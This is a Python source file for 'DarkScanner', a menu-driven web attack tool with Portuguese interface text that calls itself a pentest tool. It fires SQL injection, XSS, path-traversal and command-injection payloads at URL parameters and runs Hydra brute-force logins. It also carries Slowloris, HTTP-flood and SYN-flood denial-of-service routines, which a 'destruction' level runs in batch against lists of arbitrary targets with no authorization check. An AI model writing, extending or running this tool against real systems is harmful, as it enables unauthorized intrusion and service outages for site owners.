#!/usr/bin/env python3
"""
 DarkScanner v1.0 - Pentest Tool
 Developed by DarkHat
"""

import sys
import os
import socket
import json
import time
import subprocess
import threading
import urllib.request
import urllib.error
import urllib.parse
from urllib.parse import urlparse
from datetime import datetime

RED = "\033[91m"
GREEN = "\033[92m"
YELLOW = "\033[93m"
BLUE = "\033[94m"
CYAN = "\033[96m"
MAGENTA = "\033[95m"
WHITE = "\033[97m"
BOLD = "\033[1m"
END = "\033[0m"

class DarkScanner:
    def __init__(self):
        self.targets = []
        self.current_target = None
        self.hostname = ""
        self.ip = ""
        self.output_dir = ""
        self.tools = {}
        self.intensity = "medium"
        self.timeout = 60
        self.verbose = False
        self.current_proc = None

    def banner(self):
        os.system('clear' if os.name == 'posix' else 'cls')
        print(f"""
{RED}{BOLD}╔══════════════════════════════════════════════════════════╗
║           {CYAN}DarkScanner v1.0{RED}                             ║
║           Developed by {MAGENTA}DarkHat{RED}                             ║
╚══════════════════════════════════════════════════════════╝
{END}""")

    def get_input(self, prompt):
        try:
            return input(f"{CYAN}[?] {prompt}{END} ").strip()
        except EOFError:
            return ""

    def print_info(self, msg):
        print(f"{BLUE}[i] {msg}{END}")

    def print_success(self, msg):
        print(f"{GREEN}[+] {msg}{END}")

    def print_warning(self, msg):
        print(f"{YELLOW}[!] {msg}{END}")

    def print_error(self, msg):
        print(f"{RED}[-] {msg}{END}")

    def print_vuln(self, msg, severity="HIGH"):
        colors = {"CRITICAL": RED, "HIGH": YELLOW, "MEDIUM": BLUE, "LOW": WHITE}
        color = colors.get(severity, YELLOW)
        print(f"{color}{BOLD}[{severity}] {msg}{END}")

    def check_tool(self, tool_name):
        try:
            result = subprocess.run(['which', tool_name], capture_output=True, text=True, timeout=5)
            return result.returncode == 0
        except:
            return False

    def check_tools(self):
        self.print_info("Verificando ferramentas...")
        tools_list = {
            'nmap': 'Port Scanner', 'nikto': 'Web Vuln',
            'gobuster': 'Dir Brute', 'sqlmap': 'SQL Injection',
            'hydra': 'Brute Force', 'dirb': 'Dir Scan',
            'whatweb': 'Tech Detect', 'wfuzz': 'Fuzzer',
            'subfinder': 'Subdomains', 'httpx': 'HTTP Probe',
            'nuclei': 'Vuln Scan', 'hping3': 'SYN Flood',
        }
        missing = []
        for tool, desc in tools_list.items():
            installed = self.check_tool(tool)
            self.tools[tool] = installed
            status = f"{GREEN}✅{END}" if installed else f"{RED}❌{END}"
            print(f"   {status} {tool.ljust(12)} - {desc}")
            if not installed:
                missing.append(tool)
        
        if missing:
            print(f"\n{YELLOW}[!] Faltando: {', '.join(missing)}{END}")
            install = self.get_input("Instalar? (y/n): ")
            if install.lower() == 'y':
                for tool in missing:
                    self.print_info(f"Instalando {tool}...")
                    try:
                        subprocess.run(f"sudo apt-get install -y {tool}", shell=True, timeout=120)
                    except:
                        pass

    def run_with_monitor(self, cmd, timeout=None, label=""):
        """Executa comando com monitoramento e suporte a cancelamento"""
        if timeout is None:
            timeout = self.timeout
        
        if self.verbose:
            self.print_info(f"CMD: {cmd}")
            
        self.print_info(f"{label} (timeout: {timeout}s)...")
        self.current_proc = None
        output_buffer = []
        last_output_time = time.time()
        
        try:
            proc = subprocess.Popen(
                cmd, shell=isinstance(cmd, str),
                stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                text=True
            )
            self.current_proc = proc
            
            def read_output():
                for line in proc.stdout:
                    if line.strip():
                        output_buffer.append(line.strip())
                        # Se verbose, mostra em tempo real
                        if self.verbose:
                            print(f"   {line.strip()}")
                        last_output_time = time.time()
            
            reader = threading.Thread(target=read_output)
            reader.daemon = True
            reader.start()
            
            start = time.time()
            while proc.poll() is None:
                elapsed = time.time() - start
                idle = time.time() - last_output_time
                
                if idle > 15 and elapsed > 20:
                    self.print_warning(f"⏳ Sem output há {idle:.0f}s...")
                    last_output_time = time.time()
                
                if elapsed > timeout:
                    self.print_warning(f"⏰ Timeout ({timeout}s) - parando {label}")
                    proc.terminate()
                    try:
                        proc.wait(timeout=5)
                    except:
                        proc.kill()
                    self.current_proc = None
                    return False, output_buffer
                
                time.sleep(1)
            
            reader.join(timeout=2)
            self.current_proc = None
            
            return proc.returncode == 0, output_buffer
                
        except KeyboardInterrupt:
            self.print_warning("Ataque cancelado pelo usuário!")
            if proc:
                proc.terminate()
                try:
                    proc.wait(timeout=2)
                except:
                    proc.kill()
            self.current_proc = None
            return False, []
        except Exception as e:
            self.print_error(f"Erro: {e}")
            self.current_proc = None
            return False, []

    def setup_targets(self):
        self.banner()
        print(f"{WHITE}{BOLD}CONFIGURAÇÃO DE ALVOS{END}\n")
        print("  1 - URL única")
        print("  2 - Múltiplas URLs")
        print("  3 - Arquivo (.txt)")
        print("  4 - Lista de testes\n")
        
        choice = self.get_input("Escolha [1-4]: ")
        
        if choice == '1':
            url = self.get_input("URL (https://site.com): ")
            if self.validate_url(url):
                self.targets.append(self.current_target)
        elif choice == '2':
            print(f"{YELLOW}Digite URLs (ENTER vazio para finalizar):{END}")
            while True:
                url = self.get_input("URL: ")
                if not url:
                    break
                if self.validate_url(url):
                    self.targets.append(self.current_target)
                    self.print_success(f"Adicionado: {self.hostname}")
        elif choice == '3':
            filepath = self.get_input("Caminho do arquivo: ")
            if os.path.exists(filepath):
                with open(filepath) as f:
                    for line in f:
                        url = line.strip()
                        if url and self.validate_url(url):
                            self.targets.append(self.current_target)
                self.print_success(f"{len(self.targets)} alvos carregados")
            else:
                self.print_error("Arquivo não encontrado")
        elif choice == '4':
            test_urls = ['https://example.com', 'https://httpbin.org']
            for url in test_urls:
                if self.validate_url(url):
                    self.targets.append(self.current_target)
        
        if not self.targets:
            self.print_error("Nenhum alvo válido!")
            sys.exit(1)
        
        self.print_success(f"{len(self.targets)} alvo(s) configurado(s)")

    def validate_url(self, url):
        if not url.startswith(('http://', 'https://')):
            url = 'https://' + url
        
        self.print_info(f"Validando: {url}")
        try:
            req = urllib.request.Request(url)
            req.add_header('User-Agent', 'Mozilla/5.0 (DarkScanner/1.0)')
            resp = urllib.request.urlopen(req, timeout=10)
            self.print_success(f"✅ ONLINE - {resp.status}")
            
            self.current_target = {
                'url': url,
                'hostname': urlparse(url).hostname,
                'status': resp.status
            }
            try:
                self.current_target['ip'] = socket.gethostbyname(self.current_target['hostname'])
            except:
                self.current_target['ip'] = self.current_target['hostname']
            return True
        except Exception as e:
            self.print_error(f"❌ INACESSÍVEL: {e}")
            return False

    def set_target(self, target_dict):
        self.current_target = target_dict
        self.hostname = target_dict['hostname']
        self.ip = target_dict.get('ip', self.hostname)
        self.output_dir = f"/tmp/darkscan_{self.hostname}_{int(time.time())}"
        os.makedirs(self.output_dir, exist_ok=True)

    # ============================================
    # ATAQUES
    # ============================================

    def attack_sqli(self):
        self.print_warning(" SQL Injection")
        payloads = ["' OR '1'='1", "' OR 1=1 --", "admin'--"]
        params = ['id', 'page', 'cat', 'user', 'search', 'q']
        found = []
        for param in params:
            for payload in payloads:
                if self.verbose:
                    print(f"   Payload: {payload} em {param}")
                try:
                    url = f"{self.current_target['url']}?{param}={urllib.parse.quote(payload)}"
                    req = urllib.request.Request(url)
                    resp = urllib.request.urlopen(req, timeout=5)
                    content = resp.read().decode('utf-8', errors='ignore').lower()
                    if any(x in content for x in ['sql syntax', 'mysql_fetch', 'database error', 'ORA-']):
                        found.append(param)
                        self.print_vuln(f"SQLi em {param}!", "CRITICAL")
                        break
                except:
                    pass
        if not found:
            self.print_info("Nenhum SQLi óbvio")

    def attack_xss(self):
        self.print_warning(" XSS")
        payloads = ["<script>alert(1)</script>", "'\"><script>alert(1)</script>", "<img src=x onerror=alert(1)>"]
        params = ['q', 'search', 'query', 'id', 'page', 'name', 'comment']
        found = []
        for param in params:
            for payload in payloads:
                if self.verbose:
                    print(f"   Payload: {payload[:20]}... em {param}")
                try:
                    url = f"{self.current_target['url']}?{param}={urllib.parse.quote(payload)}"
                    req = urllib.request.Request(url)
                    resp = urllib.request.urlopen(req, timeout=5)
                    content = resp.read().decode('utf-8', errors='ignore')
                    if payload in content:
                        found.append(param)
                        self.print_vuln(f"XSS em {param}!", "CRITICAL")
                        break
                except:
                    pass
        if not found:
            self.print_info("Nenhum XSS óbvio")

    def attack_lfi(self):
        self.print_warning(" LFI")
        payloads = ["../../../../etc/passwd", "php://filter/convert.base64-encode/resource=index.php"]
        params = ['file', 'page', 'dir', 'path', 'document']
        found = []
        for param in params:
            for payload in payloads:
                if self.verbose:
                    print(f"   Payload: {payload} em {param}")
                try:
                    url = f"{self.current_target['url']}?{param}={urllib.parse.quote(payload)}"
                    req = urllib.request.Request(url)
                    resp = urllib.request.urlopen(req, timeout=5)
                    content = resp.read().decode('utf-8', errors='ignore')
                    if 'root:' in content and '/bin/bash' in content:
                        found.append(param)
                        self.print_vuln(f"LFI em {param}!", "CRITICAL")
                        break
                except:
                    pass
        if not found:
            self.print_info("Nenhum LFI óbvio")

    def attack_rce(self):
        self.print_warning(" RCE")
        payloads = [";id", "|id", "`id`", "$(id)", ";cat /etc/passwd"]
        params = ['cmd', 'command', 'exec', 'run', 'ping']
        found = []
        for param in params:
            for payload in payloads:
                if self.verbose:
                    print(f"   Payload: {payload} em {param}")
                try:
                    url = f"{self.current_target['url']}?{param}={urllib.parse.quote(payload)}"
                    req = urllib.request.Request(url)
                    resp = urllib.request.urlopen(req, timeout=5)
                    content = resp.read().decode('utf-8', errors='ignore')
                    if any(x in content for x in ['uid=', 'gid=', 'root', 'Linux']):
                        found.append(param)
                        self.print_vuln(f"RCE em {param}!", "CRITICAL")
                        break
                except:
                    pass
        if not found:
            self.print_info("Nenhum RCE óbvio")

    def attack_brute_login(self):
        self.print_warning(" Brute Force Login")
        if not self.tools.get('hydra'):
            self.print_error("Hydra não instalado")
            return
        
        users_path = f"{self.output_dir}/users.txt"
        passes_path = f"{self.output_dir}/passes.txt"
        with open(users_path, 'w') as f: f.write('admin\nroot\ntest\n')
        with open(passes_path, 'w') as f: f.write('admin\npassword\n123456\n')
        
        cmd = f"hydra -L {users_path} -P {passes_path} -t 4 {self.hostname} http-post-form '/login:username=^USER^&password=^PASS^:F=incorrect'"
        ok, output = self.run_with_monitor(cmd, timeout=180, label="Hydra")
        if ok and output:
            out_str = '\n'.join(output)
            if 'password:' in out_str.lower():
                self.print_vuln("CREDENCIAIS ENCONTRADAS!", "CRITICAL")
            if self.verbose:
                print('\n'.join(output[-10:]))

    def attack_dirbust(self):
        self.print_warning(" Directory Brute Force")
        wl = f"{self.output_dir}/common.txt"
        if not os.path.exists(wl):
            try:
                urllib.request.urlretrieve('https://raw.githubusercontent.com/danielmiessler/SecLists/master/Discovery/Web-Content/common.txt', wl)
            except:
                with open(wl, 'w') as f: f.write('admin\nlogin\nwp-admin\n.env\nconfig.php\napi\n')
        
        if self.tools.get('gobuster'):
            cmd = f"gobuster dir -u '{self.current_target['url']}' -w {wl} -t 30 -q"
            ok, output = self.run_with_monitor(cmd, timeout=120, label="Gobuster")
            if ok and output:
                found = [l for l in output if l.strip()]
                if found:
                    self.print_warning(f"{len(found)} encontrados:")
                    for f in found[:20]:
                        print(f"   {f}")
        elif self.tools.get('wfuzz'):
            cmd = f"wfuzz -c -z file,{wl} --hc 404 '{self.current_target['url']}/FUZZ'"
            ok, output = self.run_with_monitor(cmd, timeout=120, label="Wfuzz")
            if ok and output:
                found = [l for l in output if '200' in l or '301' in l]
                if found:
                    self.print_warning(f"{len(found)} encontrados:")
                    for f in found[:20]:
                        print(f"   {f}")
        else:
            self.print_info("Nenhuma ferramenta instalada")

    def attack_nikto(self):
        self.print_warning(" Nikto")
        if not self.tools.get('nikto'): return
        cmd = f"nikto -h '{self.current_target['url']}' -maxtime 45s -nossl -Tuning 12345"
        ok, output = self.run_with_monitor(cmd, timeout=60, label="Nikto")
        if ok and output:
            vulns = [l for l in output if '+' in l]
            if vulns:
                self.print_vuln(f"Nikto: {len(vulns)} itens", "HIGH")
                for v in vulns[:15]:
                    print(f"   {v}")

    def attack_nuclei(self):
        self.print_warning(" Nuclei")
        if not self.tools.get('nuclei'): return
        cmd = f"nuclei -u '{self.current_target['url']}' -t cves,vulnerabilities -severity critical,high -nc -silent"
        ok, output = self.run_with_monitor(cmd, timeout=120, label="Nuclei")
        if ok and output:
            if output:
                self.print_vuln("Nuclei encontrou vulns!", "HIGH")
                print('\n'.join(output[:20]))

    def attack_nmap(self):
        self.print_warning(" Nmap")
        if not self.tools.get('nmap'): return
        cmd = f"nmap -sV -sC -T4 --top-ports 500 {self.hostname}"
        ok, output = self.run_with_monitor(cmd, timeout=120, label="Nmap")
        if ok and output:
            print('\n'.join(output[:40]))

    def attack_whatweb(self):
        self.print_warning(" WhatWeb")
        if not self.tools.get('whatweb'): return
        cmd = f"whatweb --color=never -a 2 '{self.current_target['url']}'"
        ok, output = self.run_with_monitor(cmd, timeout=30, label="WhatWeb")
        if ok and output:
            print('\n'.join(output))

    def attack_httpx(self):
        self.print_warning(" HTTPX")
        if not self.tools.get('httpx'): return
        cmd = f"httpx -u '{self.current_target['url']}' -status-code -title -tech-detect -silent"
        ok, output = self.run_with_monitor(cmd, timeout=30, label="HTTPX")
        if ok and output:
            print('\n'.join(output))

    def attack_subdomains(self):
        self.print_warning(" Subdomains")
        if not self.tools.get('subfinder'): return
        cmd = f"subfinder -d {self.hostname} -silent"
        ok, output = self.run_with_monitor(cmd, timeout=60, label="Subfinder")
        if ok and output:
            subs = [l for l in output if l.strip()]
            if subs:
                self.print_success(f"{len(subs)} subdomínios:")
                for s in subs[:15]:
                    print(f"   {s}")

    def attack_database(self):
        self.print_warning(" Database Scan")
        db_ports = {'MySQL': 3306, 'PostgreSQL': 5432, 'MongoDB': 27017, 'Redis': 6379}
        found = []
        for db_name, port in db_ports.items():
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(2)
                if sock.connect_ex((self.hostname, port)) == 0:
                    found.append(f"{db_name}:{port}")
                    self.print_vuln(f"{db_name} na porta {port}!", "HIGH")
                sock.close()
            except:
                pass
        if found:
            self.print_vuln(f"{len(found)} DB(s) exposto(s)!", "CRITICAL")
        else:
            self.print_info("Nenhum DB exposto")

    def attack_slowloris(self):
        self.print_warning(" Slowloris DDoS")
        duration = int(self.get_input("Segundos [30]: ") or "30")
        threads = int(self.get_input("Threads [100]: ") or "100")
        killed = 0
        start = time.time()
        
        def worker():
            nonlocal killed
            try:
                while time.time() - start < duration:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    sock.settimeout(5)
                    sock.connect((self.hostname, 80))
                    sock.send(f"GET / HTTP/1.1\r\nHost: {self.hostname}\r\n".encode())
                    time.sleep(10)
                    sock.close()
                    killed += 1
            except:
                pass
        
        workers = [threading.Thread(target=worker) for _ in range(threads)]
        for w in workers: w.start()
        
        self.print_info(f"Conexões abertas: {killed}")
        time.sleep(duration)
        for w in workers: w.join(timeout=2)
        self.print_success(f"Slowloris finalizado: {killed} conexões")

    def attack_http_flood(self):
        self.print_warning(" HTTP Flood DDoS")
        duration = int(self.get_input("Segundos [30]: ") or "30")
        threads = int(self.get_input("Threads [200]: ") or "200")
        requests_made = 0
        start = time.time()
        
        def worker():
            nonlocal requests_made
            try:
                while time.time() - start < duration:
                    req = urllib.request.Request(self.current_target['url'])
                    urllib.request.urlopen(req, timeout=3)
                    requests_made += 1
            except:
                pass
        
        workers = [threading.Thread(target=worker) for _ in range(threads)]
        for w in workers: w.start()
        
        self.print_info(f"Requests: {requests_made}")
        time.sleep(duration)
        for w in workers: w.join(timeout=2)
        self.print_success(f"HTTP Flood: {requests_made} requests")

    def attack_syn_flood(self):
        self.print_warning(" SYN Flood DDoS")
        if not self.tools.get('hping3'):
            self.print_error("hping3 não instalado")
            return
        duration = int(self.get_input("Segundos [30]: ") or "30")
        cmd = f"hping3 --flood --syn -p 80 {self.ip}"
        self.print_info(f"SYN Flood: {self.ip} por {duration}s")
        proc = subprocess.Popen(cmd, shell=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        time.sleep(duration)
        proc.terminate()
        self.print_success("SYN Flood finalizado")

    # ============================================
    # MENUS
    # ============================================

    def run_attacks_by_intensity(self):
        levels = {
            'light': ['whatweb', 'httpx', 'nmap'],
            'medium': ['whatweb', 'httpx', 'nmap', 'nikto', 'dirbust', 'database', 'subdomains'],
            'heavy': ['whatweb', 'httpx', 'nmap', 'nikto', 'dirbust', 'database', 'subdomains', 'sqli', 'xss', 'lfi', 'rce', 'brute_login', 'nuclei'],
            'destruction': ['whatweb', 'httpx', 'nmap', 'nikto', 'dirbust', 'database', 'subdomains', 'sqli', 'xss', 'lfi', 'rce', 'brute_login', 'nuclei', 'slowloris', 'http_flood'],
        }
        attacks_map = {
            'whatweb': self.attack_whatweb, 'httpx': self.attack_httpx, 'nmap': self.attack_nmap,
            'nikto': self.attack_nikto, 'dirbust': self.attack_dirbust, 'database': self.attack_database,
            'subdomains': self.attack_subdomains, 'sqli': self.attack_sqli, 'xss': self.attack_xss,
            'lfi': self.attack_lfi, 'rce': self.attack_rce, 'brute_login': self.attack_brute_login,
            'nuclei': self.attack_nuclei, 'slowloris': self.attack_slowloris, 'http_flood': self.attack_http_flood,
        }
        for name in levels.get(self.intensity, []):
            if name in attacks_map:
                attacks_map[name]()

    def menu_single(self):
        self.banner()
        mode_str = f"{GREEN}ON{END}" if self.verbose else f"{RED}OFF{END}"
        print(f"{WHITE}{BOLD}MENU - {self.hostname} | Verbose: {mode_str}{END}\n")
        
        print(f"{GREEN}── INJEÇÃO ──{END}")
        print("  1  - SQL Injection    2  - XSS")
        print("  3  - LFI              4  - RCE")
        
        print(f"\n{YELLOW}── AUTENTICAÇÃO ──{END}")
        print("  5  - Brute Login")
        
        print(f"\n{BLUE}── ENUMERAÇÃO ──{END}")
        print("  6  - Dirbust          7  - Subdomains")
        print("  8  - Database Scan")
        
        print(f"\n{CYAN}── FERRAMENTAS ──{END}")
        print("  9  - Nikto            10 - Nuclei")
        print("  11 - Nmap             12 - WhatWeb")
        print("  13 - HTTPX")
        
        print(f"\n{RED}── DDoS ──{END}")
        print("  14 - Slowloris        15 - HTTP Flood")
        print("  16 - SYN Flood")
        
        print(f"\n{MAGENTA}── INTENSIDADE ──{END}")
        print("  17 - Leve    18 - Médio    19 - Forte    20 - Destruição")
        
        print(f"\n{WHITE}── OUTROS ──{END}")
        print("  21 - Rodar em TODOS os alvos")
        print(f"  [V]  - Toggle Verbose (Ver comandos/payloads)")
        print(f"  [Ctrl+C] - Cancelar Atual / Voltar")
        print(f"  0  - Sair\n")
        
        try:
            choice = self.get_input("Escolha: ")
        except KeyboardInterrupt:
            return False
        
        attacks = {
            '1': self.attack_sqli, '2': self.attack_xss, '3': self.attack_lfi,
            '4': self.attack_rce, '5': self.attack_brute_login,
            '6': self.attack_dirbust, '7': self.attack_subdomains,
            '8': self.attack_database, '9': self.attack_nikto,
            '10': self.attack_nuclei, '11': self.attack_nmap,
            '12': self.attack_whatweb, '13': self.attack_httpx,
            '14': self.attack_slowloris, '15': self.attack_http_flood,
            '16': self.attack_syn_flood,
        }
        
        if choice == '0':
            return False
        elif choice.lower() == 'v':
            self.verbose = not self.verbose
            self.print_info(f"Verbose: {self.verbose}")
        elif choice in ['17', '18', '19', '20']:
            self.intensity = {'17': 'light', '18': 'medium', '19': 'heavy', '20': 'destruction'}[choice]
            self.print_info(f"Nível: {self.intensity}")
            self.run_attacks_by_intensity()
        elif choice == '21':
            self.run_all_targets()
        elif choice in attacks:
            attacks[choice]()
        else:
            if choice:
                self.print_error("Opção inválida")
        
        return True

    def run_all_targets(self):
        self.print_warning(f"Rodando em {len(self.targets)} alvo(s)...")
        for i, target in enumerate(self.targets, 1):
            print(f"\n{RED}{BOLD}{'='*60}")
            print(f"ALVO {i}/{len(self.targets)}: {target['hostname']}")
            print(f"{'='*60}{END}")
            self.set_target(target)
            self.run_attacks_by_intensity()
            self.print_success(f"Alvo {i} concluído")
            time.sleep(1)
        self.print_success(f"Todos os {len(self.targets)} alvos finalizados!")

    def setup(self):
        self.setup_targets()
        print(f"\n{WHITE}{BOLD}NÍVEL PADRÃO{END}")
        print("  1 - Leve    2 - Médio    3 - Forte    4 - Destruição")
        choice = self.get_input("Escolha [2]: ") or "2"
        self.intensity = {'1': 'light', '2': 'medium', '3': 'heavy', '4': 'destruction'}[choice]
        self.check_tools()
        self.print_success("Pronto!")

    def run(self):
        try:
            self.setup()
            while True:
                if len(self.targets) == 1:
                    self.set_target(self.targets[0])
                else:
                    print(f"\n{WHITE}Alvos disponíveis:{END}")
                    for i, t in enumerate(self.targets, 1):
                        print(f"  {i} - {t['hostname']} ({t['url']})")
                    idx = self.get_input("Escolha alvo [1]: ") or "1"
                    if idx.isdigit() and 1 <= int(idx) <= len(self.targets):
                        self.set_target(self.targets[int(idx)-1])
                    else:
                        continue
                
                if not self.menu_single():
                    break
        except KeyboardInterrupt:
            print(f"\n{RED} Interrompido!{END}")
            if self.current_proc:
                self.current_proc.terminate()
        except Exception as e:
            print(f"\n{RED} Erro: {e}{END}")

if __name__ == '__main__':
    scanner = DarkScanner()
    scanner.run()
